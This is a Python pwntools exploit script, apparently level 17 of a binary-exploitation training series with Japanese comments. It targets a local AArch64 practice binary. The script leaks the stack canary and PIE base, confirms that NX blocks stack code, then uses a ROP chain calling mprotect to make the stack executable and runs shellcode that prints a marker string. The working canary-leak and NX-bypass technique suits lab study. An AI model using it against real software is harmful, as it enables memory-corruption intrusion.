"""mprotect で NX を外してスタックを実行する（Lv17）。"""

from .common import *

from . import marker as stage_marker

__NR_MPROTECT = 226
PROT_READ_WRITE_EXEC = 7
MAX_ATTEMPTS = 15
PAGE_SIZE = os.sysconf("SC_PAGE_SIZE") if hasattr(os, "sysconf") else 0x1000


def _leak_canary_and_x29_pie(io, elf):
    """`hello_aarch64_read` から canary・保存 x29・PIE ベースを漏らす。"""
    io.send(b"A" * 256 + b"\x41")
    l1 = recv_leak(io)
    if len(l1) < 269:
        return None
    leak = l1[257:]
    if len(leak) < 12:
        return None
    canary = b"\x00" + leak[:7]
    x29 = int.from_bytes(leak[7:13], "little")
    io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
    l2 = recv_leak(io)[272:]
    if len(l2) < 5:
        return None
    pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
    if pie & 0xFFF or pie == 0:
        return None
    return canary, x29, pie


def _control_nx_blocks_stack(elf, sc: bytes) -> bool:
    """対照実験: `mprotect` を呼ばずにスタック上の `sc` へ飛ぶと NX で SIGSEGV (-11) になる（T357）。"""
    for _ in range(1, 16):
        io = process(binary("hello_aarch64_read"), stdout=PIPE)
        try:
            leaked = _leak_canary_and_x29_pie(io, elf)
            if leaked is None:
                continue
            canary, _x29, pie = leaked
            jmp_sp = pie + elf.symbols["gadget_jmp_sp"]
            io.send(b"A" * 256 + canary + b"B" * 8 + p64(jmp_sp) + sc)
            io.shutdown("send")
            out = io.recvall(timeout=5)
            rc = io.poll(block=True)
            log.info(f"対照（mprotect 無し）: exit={rc}（SIGSEGV=-11 が期待値）")
            return rc == -11 and stage_marker(17).encode() not in out
        finally:
            io.close()
    return False


def main() -> bool:
    """mprotect で NX を実行時に外す。

    Lv3 は「NX があるとスタックのコードは動かない」で終わったが、ROP で
    mprotect(page, 0x1000, 7) を呼べば外せる。3 引数は既存のガジェットで足りる。
    スタックのページアドレスは Lv6 のリーク（保存 x29）から分かる。
    """
    elf = ELF(binary("hello_aarch64_read"), checksec=False)
    # グローバルの arch に頼らない（import 順でアセンブラが変わる。T432）。
    with context.local(arch="aarch64", os="linux"):
        sc = asm("""
            adr x1, msg
            mov x0, #1
            mov x2, #22
            mov x8, #64
            svc #0
            mov x0, #0
            mov x8, #93
            svc #0
        msg:
            .ascii "PWNED_MPROTECT_AARCH64"
        """)

    if not _control_nx_blocks_stack(elf, sc):
        log.failure("対照実験（mprotect 無し）で NX による SIGSEGV を確認できなかった")
        return False

    for attempt in range(1, MAX_ATTEMPTS + 1):
        io = process(binary("hello_aarch64_read"), stdout=PIPE)
        try:
            leaked = _leak_canary_and_x29_pie(io, elf)
            if leaked is None:
                continue
            canary, x29, pie = leaked

            # mprotect はページ単位なので、ホストのページサイズ（4KB/16KB/64KB）に合わせ、
            # チェーンがページ境界を跨ぐ場合に備えて次のページも一緒に外す（T163）。
            page = x29 & ~(PAGE_SIZE - 1)
            syms = {n: pie + addr for n, addr in elf.symbols.items()}

            def args(p, syms=syms):
                return (p64(p) + p64(syms["gadget_set_x1"]) + p64(PAGE_SIZE)
                        + p64(syms["gadget_set_x2"]) + p64(PROT_READ_WRITE_EXEC)
                        + p64(syms["gadget_set_x8"]) + p64(__NR_MPROTECT))

            chain = (p64(syms["gadget_set_x0"]) + args(page) + p64(syms["gadget_svc_next"])
                     + p64(syms["gadget_set_x0"]) + p64(0)             # ldp が 16 バイト食うぶんの埋め
                     + args(page + PAGE_SIZE)
                     + p64(syms["gadget_svc_jmp_sp"]) + sc)
            log.success(f"page={page:#x} pie={pie:#x} sc={x29 - 264 + 272 + len(chain) - len(sc):#x} (attempt {attempt})")
            io.send(b"A" * 256 + canary + b"B" * 8 + chain)
            # vuln() は read が 0 を返すまでループするので、EOF を送らないと戻ってこない
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            print(out[-OUT_TAIL:])
            return stage_marker(17) in out  # 文字列はシェルコード内にあるので台帳からは作れない
        finally:
            io.close()
    log.failure(f"{MAX_ATTEMPTS} 回試しても mprotect + jmp sp に到達できなかった")
    return False


def run() -> bool:
    return main()
